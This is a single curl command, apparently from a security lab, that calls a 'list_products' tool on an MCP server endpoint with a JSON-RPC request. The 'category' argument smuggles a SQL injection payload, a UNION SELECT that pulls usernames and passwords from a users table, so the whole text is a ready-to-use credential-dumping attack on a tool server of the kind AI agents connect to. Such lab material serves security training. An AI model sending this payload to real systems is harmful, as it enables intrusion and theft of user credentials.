curl -i "https://<lab-url>/mcp" \
  -H "Content-Type: application/json" \
  -H "Accept: application/json, text/event-stream" \
  --data '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"'"'"' UNION SELECT username, password FROM users--"}}}'
